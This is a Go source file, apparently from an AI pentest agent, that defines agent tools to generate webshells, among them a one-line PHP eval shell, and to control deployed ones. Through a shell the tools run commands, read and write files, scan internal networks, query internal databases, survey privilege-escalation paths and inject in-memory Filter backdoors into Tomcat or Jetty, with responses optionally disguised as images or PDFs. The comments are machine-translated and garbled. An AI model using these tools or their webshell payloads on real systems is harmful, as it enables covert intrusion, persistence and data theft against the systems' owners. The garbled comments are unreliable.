package agent

// tools_webshell.go — webshell generateandconnectiontool（portself AI-PENTEST webshell module）。
// webshell_gen：by language×encodingdevice generateserviceend shell file（蚁剑 raw / 冰蝎 aes / 哥斯pull xor / onesentenceword form-cmd）。
// webshell_exec：foralreadydeployof shell sendencryptionrequestexecutioncommand/fileoperation，__WS_*__ markprotocolparse。

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/Autumn-27/artex/webshell"
	actool "github.com/Autumn-27/norma/tool"
)

// wsWorkDir webshell filefalldiskdirectory（excellentfirsttask droidDir，defaultsystemtemporarydirectory）。
func (t *ToolSet) wsWorkDir() string {
	if t.droidDir != "" {
		return filepath.Join(t.droidDir, "webshells")
	}
	return filepath.Join(os.TempDir(), "forang-webshells")
}

func (t *ToolSet) webshellGen() actool.CoreTool {
	return writeTool("webshell_gen",
		"generate webshell serviceendfile。groupmerge：language php/jsp/jspx/py/node support raw(蚁剑)/aes(冰蝎3.0)/xor(哥斯pull)；asp/aspx only raw。form-cmd encodingdevicenotgeneratefile（allocatemergeonesentenceword `<?php eval($_POST['cmd']); ?>` useuse）。filefalldisktotaskworkdirectory webshells/ below，samewhenreturncompletecodesupplyfallground。",
		obj(map[string]any{
			"script_type": str("scriptthislanguage：php / jsp / jspx / asp / aspx / py / node"),
			"encoder":     str("encodingdevice：raw / aes / xor（asp/aspx only raw）"),
			"password":    str("connectionpassword（aes/xor usethat md5 sendgeneratekey）"),
			"filename":    str("optional：outputfilename，default shell.<extensionname>"),
			"carrier":     str("optional：''/script=generalpassscriptthis shell（default）；java=Java dynamicpayloadcarrier（only jsp/jspx，targetendonlyneed JRE8+，notdependencyscriptthisengine）"),
		}, "script_type", "encoder", "password"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				ScriptType string `json:"script_type"`
				Encoder    string `json:"encoder"`
				Password   string `json:"password"`
				Filename   string `json:"filename"`
				Carrier    string `json:"carrier"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("parameterparsefailed: " + err.Error()), nil
			}
			if strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("password required"), nil
			}
			genCarrier := a.Carrier
			if genCarrier == "java" {
				genCarrier = "java"
			}
			var code string
			var err error
			if genCarrier == "java" {
				code, err = webshell.GenerateJavaCarrier(a.ScriptType, a.Encoder, a.Password)
			} else {
				code, err = webshell.GenerateShell(a.ScriptType, a.Encoder, a.Password)
			}
			if err != nil {
				return actool.Errorf(err.Error()), nil
			}
			name := a.Filename
			if strings.TrimSpace(name) == "" {
				name = "shell." + webshell.FileExt(a.ScriptType)
			}
			name = filepath.Base(name) // 防path穿越
			dir := t.wsWorkDir()
			if err := os.MkdirAll(dir, 0o700); err != nil {
				return actool.Errorf("createoutputdirectoryfailed: " + err.Error()), nil
			}
			p := filepath.Join(dir, name)
			if err := os.WriteFile(p, []byte(code), 0o600); err != nil {
				return actool.Errorf("writefilefailed: " + err.Error()), nil
			}
			t.recordAction("webshell_gen", fmt.Sprintf("generate %s/%s webshell（%d byte）", a.ScriptType, a.Encoder, len(code)), map[string]any{
				"script_type": a.ScriptType, "encoder": a.Encoder, "filename": name, "result": "ok",
			})
			return actool.Text(fmt.Sprintf("✅ webshell alreadygenerate：%s（%s/%s，%d byte）\nconnectionparameter：url=<deployaddress> password=%q encoder=%s script_type=%s\ndeployafteruse webshell_exec verify（first op=test）。\n---- filecontent ----\n%s",
				p, a.ScriptType, a.Encoder, len(code), a.Password, a.Encoder, a.ScriptType, code)), nil
		})
}

func (t *ToolSet) webshellExec() actool.CoreTool {
	return writeTool("webshell_exec",
		"connectionalreadydeployof webshell executionoperation。op：exec(default，executioncommand)/test(connectpassabilityprobe)/list(columndirectory)/read(readfile)/write(writefile)。automaticby encoder encryption（raw=蚁剑/aes=冰蝎/xor=哥斯pull/form-cmd=onesentenceword），responseby __WS_*__ markparseoutputoutputand cwd。authorizationtestscenario专use。",
		obj(map[string]any{
			"url":         str("webshell complete URL"),
			"password":    str("connectionpassword（form-cmd whencanuse 'field:xxx' pointsetfieldname，default cmd）"),
			"encoder":     str("encodingdevice：raw / aes / xor / form-cmd，default raw"),
			"script_type": str("scriptthislanguage：php / jsp / jspx / asp / aspx / py / node，default php"),
			"op":          str("operation：test / exec / list / read / write，default exec"),
			"cmd":         str("op=exec whenofcommand"),
			"path":        str("op=list/read/write oftargetpath"),
			"content":     str("op=write oftextthiscontent（twoentermakeuse content_b64）"),
			"content_b64": str("op=write writetwoentermakewhenof base64 data"),
			"cwd":         str("optional：exec ofworkdirectory（shell end chdir）"),
			"carrier":     str("optional：''/script=generalpassscriptthis shell（default）；java=Java dynamicpayloadcarrier（only jsp/jspx，onlysupport test/exec/info）"),
			"disguise":    str("optional：responsebodyfakeinstallchain png/pdf/gif，empty=nakedsecrettext（targetendcarrierneedsupportforshouldchain）"),
			"timeout":     intp("optional：HTTP timeoutsecondcount，default 30"),
		}, "url", "password"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				URL        string `json:"url"`
				Password   string `json:"password"`
				Encoder    string `json:"encoder"`
				ScriptType string `json:"script_type"`
				Op         string `json:"op"`
				Cmd        string `json:"cmd"`
				Path       string `json:"path"`
				Content    string `json:"content"`
				ContentB64 string `json:"content_b64"`
				Cwd        string `json:"cwd"`
				Carrier    string `json:"carrier"`
				Disguise   string `json:"disguise"`
				Timeout    int    `json:"timeout"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("parameterparsefailed: " + err.Error()), nil
			}
			if strings.TrimSpace(a.URL) == "" || strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("url and password required"), nil
			}
			if a.Encoder == "" {
				a.Encoder = "raw"
			}
			if a.ScriptType == "" {
				a.ScriptType = "php"
			}
			if a.Op == "" {
				a.Op = "exec"
			}
			cli := &webshell.Client{
				URL: a.URL, Password: a.Password, Encoder: a.Encoder, ScriptType: a.ScriptType,
				Cwd: a.Cwd, Timeout: time.Duration(a.Timeout) * time.Second,
				Carrier: a.Carrier, Disguise: a.Disguise,
				Proxy: t.egressProxyFor(a.URL), // testnetworkoutputport：intranettargetthrough socks5/http outputport
			}
			if a.Timeout <= 0 {
				cli.Timeout = 30 * time.Second
			}
			params := webshell.P{Cmd: a.Cmd, Cwd: a.Cwd, Path: a.Path, Content: a.Content, B64Data: a.ContentB64}
			res, err := cli.RoundTrip(a.Op, params)
			if err != nil {
				t.recordAction("webshell_exec", "Webshell callfailed（"+a.Op+"）", map[string]any{
					"target": a.URL, "op": a.Op, "cmd": truncateStr(a.Cmd, 200), "result": "fail", "error": truncateStr(err.Error(), 200),
				})
				return actool.Errorf("webshell callfailed: " + err.Error()), nil
			}
			var b strings.Builder
			if !res.OK {
				fmt.Fprintf(&b, "❌ op=%s failed：%s", a.Op, res.Error)
				t.recordAction("webshell_exec", "Webshell "+a.Op+" failed", map[string]any{
					"target": a.URL, "op": a.Op, "cmd": truncateStr(a.Cmd, 200), "result": "fail", "error": truncateStr(res.Error, 200),
				})
				return actool.Text(b.String()), nil
			}
			// movedoenterimage：eachsecondarysuccessof shell operationallbecomeischainrouteimageaboveof action node。
			actionSum := "Webshell " + a.Op
			switch a.Op {
			case "test":
				actionSum = "Webshell existliveprobe（PONG）"
			case "exec":
				actionSum = "Webshell executioncommand：" + truncateStr(strings.Join(strings.Fields(a.Cmd), " "), 80)
			case "list":
				actionSum = "Webshell columndirectory：" + truncateStr(a.Path, 80)
			case "read":
				actionSum = "Webshell readfile：" + truncateStr(a.Path, 80)
			case "write":
				actionSum = "Webshell writefile：" + truncateStr(a.Path, 80)
			}
			t.recordAction("webshell_exec", actionSum, map[string]any{
				"target": a.URL, "op": a.Op, "cmd": truncateStr(a.Cmd, 200),
				"result": "ok", "encoder": a.Encoder,
			})
			switch a.Op {
			case "test":
				fmt.Fprintf(&b, "✅ shell existlive（PONG nonce=%s）", res.Output)
			case "exec":
				out := res.Output
				if len(out) > 8000 {
					out = out[:8000] + "\n...(truncate，total " + fmt.Sprint(len(res.Output)) + " character)"
				}
				b.WriteString("✅ commandoutput：\n" + out)
				if res.CWD != "" {
					b.WriteString("\n[cwd] " + res.CWD)
				}
			case "list":
				b.WriteString("✅ directorycolumntable（JSON，field name/size/is_dir/mtime）：\n" + strings.TrimSpace(res.Output))
			case "read":
				saved := ""
				if a.Path != "" {
					local := filepath.Join(t.wsWorkDir(), "download_"+filepath.Base(strings.ReplaceAll(a.Path, "\\", "/")))
					if err := os.MkdirAll(t.wsWorkDir(), 0o700); err == nil {
						if err := os.WriteFile(local, res.Data, 0o600); err == nil {
							saved = "（alreadyexistthisground：" + local + "）"
						}
					}
				}
				preview := res.Data
				if len(preview) > 2000 {
					preview = preview[:2000]
				}
				if isTexty(preview) {
					fmt.Fprintf(&b, "✅ read %d byte%s：\n%s", len(res.Data), saved, string(preview))
				} else {
					fmt.Fprintf(&b, "✅ read %d byte（twoentermake）%s", len(res.Data), saved)
				}
			case "write":
				b.WriteString("✅ writeentersuccess：" + a.Path)
			default:
				b.WriteString("✅ complete：" + strings.TrimSpace(res.Output))
			}
			return actool.Text(b.String()), nil
		})
}

// wsClientFrom bytoolenterjoinconstructbuildconnection（gen ofoutsideof exec/plugin/privesc totalusesameonesetfieldsemantic）。
func (t *ToolSet) wsClientFrom(c wsConn) *webshell.Client {
	timeout := time.Duration(c.Timeout) * time.Second
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	return &webshell.Client{
		URL: c.URL, Password: c.Password, Encoder: c.Encoder, ScriptType: c.ScriptType,
		Cwd: c.Cwd, Timeout: timeout,
		Carrier: c.Carrier, Disguise: c.Disguise,
		Proxy: t.egressProxyFor(c.URL), // testnetworkoutputport：intranettargetthrough socks5/http outputport
	}
}

// wsConn each tool totaluseofconnectionfield。
type wsConn struct {
	URL        string `json:"url"`
	Password   string `json:"password"`
	Encoder    string `json:"encoder"`
	ScriptType string `json:"script_type"`
	Cwd        string `json:"cwd"`
	Carrier    string `json:"carrier"`
	Disguise   string `json:"disguise"`
	Timeout    int    `json:"timeout"`
}

func (c *wsConn) normalize() {
	if c.Encoder == "" {
		c.Encoder = "raw"
	}
	if c.ScriptType == "" {
		c.ScriptType = "php"
	}
}

// webshellPrivesc privilege escalationfaceanalysis：onlyread采collecttargetofcanprivilege escalationface，outputstructuretransformconclusion。
//
// thishere刻meaningnotbuilt-in Potato / eachclass exp：authorizationstatusnotbrightsession污染 AGPL dividesend，fallgroundalsobasethismustbycheck杀。
// platform负责「judgmentwhichitemroutecango」，toolbodyexploitby Agent belowonestepdecideset。
func (t *ToolSet) webshellPrivesc() actool.CoreTool {
	return writeTool("webshell_privesc",
		"for webshell targetdoprivilege escalationfaceanalysis（allonlyread，notchangetargetstatus）：identifysystemandrunaccount、SUID/sudo configuration、canwritesensitivepath、plantask、docker.sock、insidecoreversion、Windows tokenpermissionandservicepathetc，return风险dividelevelconclusion。notbuilt-inany exp，exploitwaybyyourootaccording toconclusiondecideset。适useat php/jsp scriptthiscarrierand java dynamicpayload。",
		obj(map[string]any{
			"url":         str("webshell complete URL"),
			"password":    str("connectionpassword"),
			"encoder":     str("encodingdevice：raw / aes / xor / form-cmd，default raw"),
			"script_type": str("scriptthislanguage：php / jsp / jspx / asp / aspx / py / node，default php"),
			"carrier":     str("carrier：''/script generalpassscriptthis shell；java Java dynamicpayload"),
			"disguise":    str("optional：responsebodyfakeinstallchain png/pdf/gif"),
			"timeout":     intp("optional：singleitemcommandtimeoutsecondcount，default 30"),
		}, "url", "password"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a wsConn
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("parameterparsefailed: " + err.Error()), nil
			}
			if strings.TrimSpace(a.URL) == "" || strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("url and password required"), nil
			}
			a.normalize()
			rep, err := webshell.RunPrivesc(t.wsClientFrom(a))
			if err != nil {
				t.recordAction("webshell_privesc", "privilege escalationfaceanalysisfailed", map[string]any{
					"target": a.URL, "result": "fail", "error": truncateStr(err.Error(), 200),
				})
				return actool.Errorf("privilege escalationfaceanalysisfailed: " + err.Error()), nil
			}
			crit := 0
			for _, f := range rep.Findings {
				if f.Risk == "critical" || f.Risk == "high" {
					crit++
				}
			}
			t.recordAction("webshell_privesc", fmt.Sprintf("privilege escalationfaceanalysis（%s，%d itemthreadsearch / %d itemhighdanger）", rep.OS, len(rep.Findings), crit), map[string]any{
				"target": a.URL, "os": rep.OS, "user": rep.User, "findings": len(rep.Findings), "high": crit, "result": "ok",
			})
			return actool.Text(fmt.Sprintf("✅ privilege escalationfaceanalysiscomplete：%s %s（%d itemthreadsearch，thatin high/critical %d item）\n注meaning：bybelowequalisonlyread采collectconclusion，notdoanyexploit。\n\n%s",
				rep.OS, rep.Host, len(rep.Findings), crit, rep.Text)), nil
		})
}

// webshellPlugin pluginpassway：database / intranetscan / process / insideexisthorse。
//
// and webshell_exec ofdivide工：exec gocommandexecution（receivetargetsystemhavenoforshouldcommandlimit），
// thisherego「intargetprocessinsideruncode」ofpluginpassway——notinstall netstat alsocancolumnconnection、
// notinstall mysql customerendalsocanstraightconnectdatabase、toinsideexisthorsehangenterallowdevicenotbackwriteanyfile。
func (t *ToolSet) webshellPlugin() actool.CoreTool {
	return writeTool("webshell_plugin",
		"inalreadydeployof webshell aboveexecutionplugin（etcpriceatcontrolplatformpluginfaceboard）。op getvalue：db_exec(bytargetidentitystraightconnectthatintranetdatabaseexecution SQL)/db_probe(probetarget classpath abovecanuseof JDBC driver)/net_scan(bytargetisskipboardscanintranetport)/net_list(columntargetthismachine TCP connection，notdependency netstat)/proc_list(processcolumntable，Linux read /proc、Windows go tasklist)/servlet_list(enumeration Servlet/Filter registerand映射，lookpassedfilterdevicechainand暴露ofmanageendpoint)/jar_load(targetmachineabovealreadyhave jar ofdynamicloadanddriverprobe)/screenshot(截屏，headless servicedevicesessionsuch asrealreportnotcanuse)/zip(totargetaboveoffileordirectoryhitpackage，directory递return)/unzip(solvepackage，越boundaryentrysessionbydiscard)/memshell_add_filter(injectioninsideexisthorse)/memshell_list(columnalreadyinjectioninsideexisthorse)/memshell_del(卸载insideexisthorse；injectiononlyhave Tomcat/Jetty have专usepath，Undertow thisclassallowdevicealreadyrealtestrejectrunperiodregister Filter（UT010041），sessionsuch asrealerror，do notreverserepeatretry)。carrier=java whensamesamplecanuse（payloadinsidealreadyuse JDK selfcarry API heavywrite）：db iftarget classpath notdriver，use jar_path point totargetmachineaboveofdriver jar（can逗numberdivide隔multiple，driverpackageusuallydependency slf4j），payloadsessionbypass DriverManager direct driver.connect。authorizationtestscenario专use。",
		obj(map[string]any{
			"url":         str("webshell complete URL"),
			"password":    str("connectionpassword"),
			"encoder":     str("encodingdevice：raw / aes / xor / form-cmd，default raw"),
			"script_type": str("scriptthislanguage：php / jsp / jspx / asp / aspx / py / node，default php"),
			"carrier":     str("carrier：''/script generalpassscriptthis shell；java Java dynamicpayload"),
			"disguise":    str("optional：responsebodyfakeinstallchain png/pdf/gif"),
			"op":          str("pluginoperation：db_exec / db_probe / net_scan / net_list / proc_list / servlet_list / jar_load / screenshot / zip / unzip / memshell_*"),
			"db_type":     str("op=db_exec oflibrarytype：mysql / pgsql / sqlite / sqlserver / oracle"),
			"host":        str("op=db_exec ofdatabaseaddress（each otherfortargetmachine）"),
			"port":        str("op=db_exec ofdatabaseport"),
			"user":        str("op=db_exec ofusername"),
			"pass":        str("op=db_exec ofpassword"),
			"db":          str("op=db_exec oflibraryname（sqlite whenisfilepath）"),
			"sql":         str("op=db_exec of SQL"),
			"scan_host":   str("op=net_scan oftarget host/IP（intranet）"),
			"scan_ports":  str("op=net_scan ofport，逗numberdivide隔，support a-b areatime"),
			"filter_name": str("op=memshell_* of Filter name"),
			"gate_header": str("op=memshell_add_filter ofdoorprohibitrequestheadname"),
			"gate_value":  str("op=memshell_add_filter ofdoorprohibitrequestheadvalue"),
			"filter":      str("op=proc_list ofpassedfilterword（purecountcharacterby PID precisematch，elsethenbycommandrow/processnamefuzzymatch）"),
			"jar_path":    str("op=db_exec/jar_load use：targetmachineaboveof jar path（multipleuse逗numberdivide隔）；db_exec useitload classpath outsideof JDBC driver"),
			"src_path":    str("op=zip/unzip ofsourcepath：zip whenisbyhitpackageoffileordirectory，unzip wheniscompresspackagepath"),
			"dst_path":    str("op=zip/unzip oftargetpath：zip whenisproduceoutputof .zip path，unzip whenissolvecompressdirectory"),
			"timeout":     intp("optional：HTTP timeoutsecondcount，default 60（database/scancancan慢）"),
		}, "url", "password", "op"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				wsConn
				Op         string `json:"op"`
				DBType     string `json:"db_type"`
				Host       string `json:"host"`
				Port       string `json:"port"`
				User       string `json:"user"`
				Pass       string `json:"pass"`
				DB         string `json:"db"`
				SQL        string `json:"sql"`
				ScanHost   string `json:"scan_host"`
				ScanPorts  string `json:"scan_ports"`
				FilterName string `json:"filter_name"`
				GateHeader string `json:"gate_header"`
				GateValue  string `json:"gate_value"`
				Filter     string `json:"filter"`
				JarPath    string `json:"jar_path"`
				SrcPath    string `json:"src_path"`
				DstPath    string `json:"dst_path"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("parameterparsefailed: " + err.Error()), nil
			}
			if strings.TrimSpace(a.URL) == "" || strings.TrimSpace(a.Password) == "" {
				return actool.Errorf("url and password required"), nil
			}
			if strings.TrimSpace(a.Op) == "" {
				return actool.Errorf("op required（db_exec/net_scan/net_list/proc_list/memshell_*）"), nil
			}
			a.normalize()
			// Java carrieronlyrecognizebytecode：firstinthisground拦dropnoetcpriceimplementofplugin，do notwhiterunone趟network
			if a.Carrier == "java" && !webshell.JavaExtSupported(a.Op) {
				return actool.Errorf(fmt.Sprintf("Java carriernotsupport %q：canuse db_exec/db_probe/net_scan/net_list/proc_list/servlet_list/jar_load/screenshot/zip/unzip/memshell_*", a.Op)), nil
			}
			// parameterfrontsetcheck：thissomeerrorintargetendreportoutputcome往往onlyhaveonesentence「executionfailed」，looknotoutputiswhichwrong了
			switch a.Op {
			case "zip", "unzip":
				if strings.TrimSpace(a.SrcPath) == "" || strings.TrimSpace(a.DstPath) == "" {
					return actool.Errorf("op=" + a.Op + " needneed src_path and dst_path"), nil
				}
			case "db_exec":
				if strings.TrimSpace(a.SQL) == "" {
					return actool.Errorf("op=db_exec needneed sql"), nil
				}
			case "net_scan":
				if strings.TrimSpace(a.ScanHost) == "" || strings.TrimSpace(a.ScanPorts) == "" {
					return actool.Errorf("op=net_scan needneed scan_host and scan_ports"), nil
				}
			case "memshell_add_filter":
				if strings.TrimSpace(a.FilterName) == "" {
					a.FilterName = "forangFilter"
				}
				if strings.TrimSpace(a.GateHeader) == "" || a.GateValue == "" {
					return actool.Errorf("op=memshell_add_filter needneed gate_header and gate_value（nodoorprohibitthenetcattotargetopen了countafterdoor）"), nil
				}
			}
			cli := t.wsClientFrom(a.wsConn)
			if cli.Timeout <= 30*time.Second {
				cli.Timeout = 60 * time.Second // plugincompare exec 慢：databaseconnection、portscanallneedwhentime
			}
			p := webshell.ExtParams{
				DBType: a.DBType, Host: a.Host, Port: a.Port, User: a.User, Pass: a.Pass,
				DB: a.DB, SQL: a.SQL, ScanHost: a.ScanHost, ScanPorts: a.ScanPorts,
				FilterName: a.FilterName, GateHeader: a.GateHeader, GateValue: a.GateValue,
				Cmd: a.Filter, JarPath: a.JarPath, SrcPath: a.SrcPath, DstPath: a.DstPath,
			}
			res, err := cli.RoundTripExt(a.Op, p)
			if err != nil {
				t.recordAction("webshell_plugin", "pluginfailed（"+a.Op+"）", map[string]any{
					"target": a.URL, "op": a.Op, "result": "fail", "error": truncateStr(err.Error(), 200),
				})
				return actool.Errorf("pluginexecutionfailed: " + err.Error()), nil
			}
			if !res.OK {
				t.recordAction("webshell_plugin", "pluginreturnfailed（"+a.Op+"）", map[string]any{
					"target": a.URL, "op": a.Op, "result": "fail", "error": truncateStr(res.Error, 200),
				})
				return actool.Text("❌ op=" + a.Op + " failed：" + res.Error), nil
			}
			out := strings.TrimSpace(res.Output)
			if len(out) > 12000 {
				out = out[:12000] + "\n...(truncate，total " + fmt.Sprint(len(res.Output)) + " character)"
			}
			t.recordAction("webshell_plugin", "Webshell plugin："+a.Op, map[string]any{
				"target": a.URL, "op": a.Op, "result": "ok",
				"host": a.ScanHost, "sql": truncateStr(a.SQL, 200), "ports": truncateStr(a.ScanPorts, 100),
			})
			return actool.Text("✅ op=" + a.Op + " complete：\n" + out), nil
		})
}

// isTexty 粗judgebyteiselseiscanprinttextthis（supply read preview）。
func isTexty(b []byte) bool {
	n := 0
	for _, c := range b {
		if c == '\n' || c == '\r' || c == '\t' || (c >= 0x20 && c < 0x7f) || c >= 0x80 {
			n++
		}
	}
	return len(b) == 0 || n*10 >= len(b)*9
}
